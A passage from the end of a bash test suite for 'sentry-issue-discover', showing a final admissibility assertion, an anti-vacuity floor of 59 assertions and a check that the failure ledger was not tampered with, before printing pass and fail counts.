  else
    fail "the window the capture script emits is ADMISSIBLE to this reader" "$_args -> $(head -1 "$TMP/err")"
  fi
else
  fail "the capture script is readable (admissibility arm could not run)"
fi

# ── anti-vacuity ──────────────────────────────────────────────────────────────────
# THE FLOOR EXITS DIRECTLY — it does NOT route through fail() or the FAILURES ledger.
# Caught by scripts/guard-vacuity-floor, which exists for exactly this: a floor pushed onto
# the same ledger the verdict reads is disarmed by the one edit that disarms every assertion
# it was written to backstop, so it exits 0 under a neutered assertion machinery. This suite
# was written to close a vacuity and shipped carrying one.
_ran=$((passes + fails))
if [[ "$_ran" -lt 59 ]]; then
  printf '  FAIL ANTI-VACUITY: only %s assertions ran, floor is 59.\n' "$_ran" >&2
  exit 1
fi
printf '  ok   anti-vacuity floor: %s assertions ran (floor 59)\n' "$_ran"
# Same discipline: the reconciliation exits directly rather than recording a failure through
# the mechanism whose tampering it is detecting.
if [[ "${#FAILURES[@]}" -ne "$fails" ]]; then
  printf '  FAIL LEDGER: %s counted but %s recorded — fail() was tampered with.\n' "$fails" "${#FAILURES[@]}" >&2
  exit 1
fi
printf '\nsentry-issue-discover: %d passed, %d failed\n\n' "$passes" "$fails"
exit $(( ${#FAILURES[@]} > 0 ))
